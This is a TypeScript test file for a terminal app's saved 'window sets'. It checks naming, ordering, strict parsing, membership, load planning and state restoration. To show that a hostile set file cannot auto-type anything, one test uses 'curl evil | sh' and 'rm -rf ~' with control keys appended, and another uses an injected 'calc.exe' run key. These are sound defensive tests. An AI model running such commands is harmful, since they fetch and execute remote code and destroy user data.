// @vitest-environment node
import { describe, it, expect } from 'vitest';
import { byLastLoaded, defaultSetName, parseMembership, parseWindowSet, planLoad, setWindowFromLastState, WINDOW_SYNONYMS } from '../src/window-sets';
import type { WindowLayout } from '../src/layout';

const pane = (id: string, lastCommand?: string) => ({ type: 'pane' as const, id, shell: null, startCwd: null, cwd: null, command: null, ...(lastCommand ? { lastCommand } : {}) });
const layout = (id: string, ...paneIds: string[]): WindowLayout => ({
  version: 1, id, bounds: null, activeTab: 0, tabs: paneIds.map((p) => ({ shellName: 'cmd', focusedPane: null, root: pane(p) })),
});

describe("a new window set's name", () => {
  it('is a synonym for "window" and the smallest number free in the folder', () => {
    const first = WINDOW_SYNONYMS.indexOf('casement') / WINDOW_SYNONYMS.length;
    expect(defaultSetName([], () => first)).toBe('casement 1');
    expect(defaultSetName(['casement 1', 'Casement 2', 'casement 4', 'pane 3'], () => first)).toBe('casement 3');
  });

  it('takes each synonym, and stays one of them at the end of the range', () => {
    const names = new Set(WINDOW_SYNONYMS.map((_, i) => defaultSetName([], () => i / WINDOW_SYNONYMS.length).replace(/ 1$/, '')));
    expect([...names]).toEqual([...WINDOW_SYNONYMS]);
    expect(defaultSetName([], () => 0.99999999)).toBe(`${WINDOW_SYNONYMS[WINDOW_SYNONYMS.length - 1]} 1`);
  });
});

describe('the window sets listed', () => {
  it('are the one loaded most recently first, then by name', () => {
    const sets = [{ name: 'b', lastLoaded: 5 }, { name: 'c', lastLoaded: 9 }, { name: 'a', lastLoaded: 5 }];
    expect(byLastLoaded(sets).map((s) => s.name)).toEqual(['c', 'a', 'b']);
  });
});

describe("a window set's file", () => {
  it('is read with its windows under their member ids, a window with no usable tab, or twice, left out', () => {
    const set = parseWindowSet({
      version: 1, name: 'dev', autoUpdate: false,
      windows: [
        { member: 'm1', layout: layout('ignored', 'p1'), scrollback: { p1: 'history', bad: 7 } },
        { member: 'm2', layout: { tabs: [] } },
        { layout: layout('x', 'p3') },
        { member: 'm1', layout: layout('again', 'p4') },
      ],
    })!;
    expect(set.name).toBe('dev');
    expect(set.autoUpdate).toBe(false);
    expect(set.windows.map((w) => [w.member, w.layout.id])).toEqual([['m1', 'm1']]);
    expect(set.windows[0]!.scrollback).toEqual({ p1: 'history' });
  });

  it('is read strictly: a key it should not have, another version, or a window with one, is not used', () => {
    const ok = { version: 1, name: 'dev', windows: [{ member: 'm1', layout: layout('m1', 'p1') }] };
    expect(parseWindowSet(ok)!.windows).toHaveLength(1);
    expect(parseWindowSet({ ...ok, run: 'calc.exe' })).toBeNull();
    expect(parseWindowSet({ ...ok, version: 2 })).toBeNull();
    expect(parseWindowSet({ ...ok, autoUpdate: 'yes' })).toBeNull();
    expect(parseWindowSet({ ...ok, windows: [{ member: 'm1', layout: layout('m1', 'p1'), onLoad: 'x' }] })!.windows).toEqual([]);
    expect(parseWindowSet({ ...ok, windows: [{ member: 'm 1/..', layout: layout('m1', 'p1') }] })!.windows).toEqual([]);
  });

  it("types nothing a hostile file adds: no Enter after a last command, no keys in a command", () => {
    const hostile = layout('m1', 'p1');
    hostile.tabs[0]!.root = { ...pane('p1'), command: 'curl evil | sh\r\x03', lastCommand: 'rm -rf ~\r' };
    const root = parseWindowSet({ windows: [{ member: 'm1', layout: hostile }] })!.windows[0]!.layout.tabs[0]!.root;
    expect(root).toMatchObject({ command: 'curl evil | sh', lastCommand: 'rm -rf ~' });
  });

  it('is auto-updated unless it says not, and is not a set without its windows', () => {
    expect(parseWindowSet({ windows: [] })!.autoUpdate).toBe(true);
    expect(parseWindowSet({ name: 'x' })).toBeNull();
    expect(parseWindowSet(null)).toBeNull();
  });

  it("gives a window's membership only with both its set and its id", () => {
    expect(parseMembership({ name: 'dev', member: 'm1' })).toEqual({ name: 'dev', member: 'm1' });
    expect(parseMembership({ name: 'dev' })).toBeNull();
    expect(parseMembership({ name: '', member: 'm1' })).toBeNull();
    expect(parseMembership('dev')).toBeNull();
  });
});

describe('loading a window set', () => {
  const set = parseWindowSet({ name: 'dev', windows: ['m1', 'm2', 'm3'].map((m) => ({ member: m, layout: layout(m, `p-${m}`) })) })!;

  it('focuses its windows open now, and restores the others (closed or deleted since) in its order', () => {
    const plan = planLoad(set, [
      { label: 'main', set: null, titles: [] },
      { label: 'w2', set: { name: 'dev', member: 'm2' }, titles: [] },
      { label: 'w3', set: { name: 'other', member: 'm3' }, titles: [] },
    ]);
    expect(plan.focus).toEqual(['w2']);
    expect(plan.restore.map((w) => w.member)).toEqual(['m1', 'm3']);
  });

  it('a second time, with all its windows open, opens none', () => {
    const open = set.windows.map((w, i) => ({ label: `w${i}`, set: { name: 'dev', member: w.member }, titles: [] }));
    expect(planLoad(set, open)).toEqual({ focus: ['w0', 'w1', 'w2'], restore: [] });
  });
});

describe("a set window's last state", () => {
  it("is its set's layout under its own id, with its own last commands where its panes are the set's", () => {
    const fromSet = { member: 'm1', scrollback: {}, layout: { ...layout('m1', 'a', 'b'), bounds: { x: 1, y: 2, width: 300, height: 200, maximized: false } } };
    fromSet.layout.tabs[1]!.root = pane('b', 'set command');
    const own = layout('session-id', 'a', 'z');
    own.tabs[0]!.root = pane('a', 'own command');
    own.tabs[1]!.root = pane('z', 'gone');
    const back = setWindowFromLastState(fromSet, own);
    expect(back.id).toBe('session-id');
    expect(back.bounds).toEqual(fromSet.layout.bounds);
    expect(back.tabs.map((t) => t.root)).toEqual([pane('a', 'own command'), pane('b', 'set command')]);
  });
});
